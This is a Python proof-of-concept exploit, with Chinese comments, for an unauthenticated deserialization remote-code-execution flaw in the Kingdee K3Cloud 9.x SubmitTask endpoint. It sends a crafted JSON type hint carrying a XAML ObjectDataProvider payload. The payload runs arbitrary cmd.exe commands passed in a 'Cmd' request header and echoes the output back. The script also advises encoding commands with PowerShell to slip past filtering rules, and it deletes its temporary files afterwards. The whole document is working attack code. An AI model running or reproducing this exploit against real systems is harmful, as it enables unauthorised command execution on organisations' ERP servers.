#!/usr/bin/env python3
"""
金蝶云星空 K3Cloud 9.x SubmitTask 反序列化 RCE —— 请求头驱动命令版
命令通过 Cmd 请求头传入（与流通 PoC 相同形态），body 为可复用静态模板
实测: 9.0.553.10 默认配置、未认证、单请求回显
用法: python poc_k3cloud_91_hdr.py "whoami"  /  python poc_k3cloud_91_hdr.py "tasklist /SVC"
注意: 头值避免 > & \ 等元字符（拦截规则会静默阉割）; 复杂命令用 powershell -NoP -Enc <b64>
"""
import json, os, sys, time, urllib.request

CMD = " ".join(sys.argv[1:]) or "whoami"
URL = "http://127.0.0.1/k3cloud/Kingdee.BOS.ServiceFacade.ServicesStub.Computing.BackAppService.SubmitTask.common.kdsvc"
REQF = r"C:\Windows\Temp\k3req.txt"
OUTF = r"C:\Windows\Temp\k3echo.txt"

EXTRACT = '/c for /f "tokens=1* delims=: " %a in (\'findstr /b "Cmd:" ' + REQF + '\') do %b&gt;' + OUTF + ' 2&gt;&amp;1'

XAML = (
 '<lc:ResourceDictionary'
 ' xmlns:lc="http://schemas.microsoft.com/winfx/2006/xaml/presentation"'
 ' xmlns:x="http://schemas.microsoft.com/winfx/2006/xaml"'
 ' xmlns:sys="clr-namespace:System;assembly=mscorlib"'
 ' xmlns:web="clr-namespace:System.Web;assembly=System.Web"'
 ' xmlns:diag="clr-namespace:System.Diagnostics;assembly=System">'
 '<lc:ObjectDataProvider x:Key="s" MethodName="SaveAs">'
   '<lc:ObjectDataProvider.ObjectInstance>'
     '<lc:ObjectDataProvider MethodName="get_Request">'
       '<lc:ObjectDataProvider.ObjectInstance><x:Static Member="web:HttpContext.Current"/></lc:ObjectDataProvider.ObjectInstance>'
     '</lc:ObjectDataProvider>'
   '</lc:ObjectDataProvider.ObjectInstance>'
   '<lc:ObjectDataProvider.MethodParameters>'
     '<sys:String>' + REQF + '</sys:String>'
     '<sys:Boolean>True</sys:Boolean>'
   '</lc:ObjectDataProvider.MethodParameters>'
 '</lc:ObjectDataProvider>'
 '<lc:ObjectDataProvider x:Key="r" ObjectType="{x:Type diag:Process}" MethodName="Start">'
   '<lc:ObjectDataProvider.MethodParameters>'
     '<sys:String>cmd.exe</sys:String>'
     '<sys:String>' + EXTRACT + '</sys:String>'
   '</lc:ObjectDataProvider.MethodParameters>'
 '</lc:ObjectDataProvider>'
 '<lc:ObjectDataProvider x:Key="w" MethodName="WaitForExit">'
   '<lc:ObjectDataProvider.ObjectInstance><lc:StaticResource ResourceKey="r"/></lc:ObjectDataProvider.ObjectInstance>'
 '</lc:ObjectDataProvider>'
 '<lc:ObjectDataProvider x:Key="e" MethodName="WriteFile">'
   '<lc:ObjectDataProvider.ObjectInstance>'
     '<lc:ObjectDataProvider MethodName="get_Response">'
       '<lc:ObjectDataProvider.ObjectInstance><x:Static Member="web:HttpContext.Current"/></lc:ObjectDataProvider.ObjectInstance>'
     '</lc:ObjectDataProvider>'
   '</lc:ObjectDataProvider.ObjectInstance>'
   '<lc:ObjectDataProvider.MethodParameters>'
     '<sys:String>' + OUTF + '</sys:String>'
   '</lc:ObjectDataProvider.MethodParameters>'
 '</lc:ObjectDataProvider>'
 '</lc:ResourceDictionary>')

HINT = ("Kingdee.BOS.BusinessEntity.ResultInfo`1[[System.Windows.Data.ObjectDataProvider, "
        "PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35]], "
        "Kingdee.BOS.BusinessEntity")
XR = ("System.Windows.Markup.XamlReader, PresentationFramework, Version=4.0.0.0, "
      "Culture=neutral, PublicKeyToken=31bf3856ad364e35")

task = {"___InstClassType__": HINT,
        "Result": {"MethodParameters": [XAML], "MethodName": "Parse", "ObjectType": XR}}

req = urllib.request.Request(URL, data=json.dumps({"task": task}).encode("utf-8"),
    headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0", "Cmd": CMD},
    method="POST")
with urllib.request.urlopen(req, timeout=240) as r:
    body = r.read().decode("gbk", "replace")
echo = body.split("response_error")[0]
print("HTTP", r.status, "| 命令:", CMD)
print("==== 回显 ====")
print(echo.strip() or "(无输出)")
for f in (REQF, OUTF):
    try: os.remove(f)
    except OSError: pass
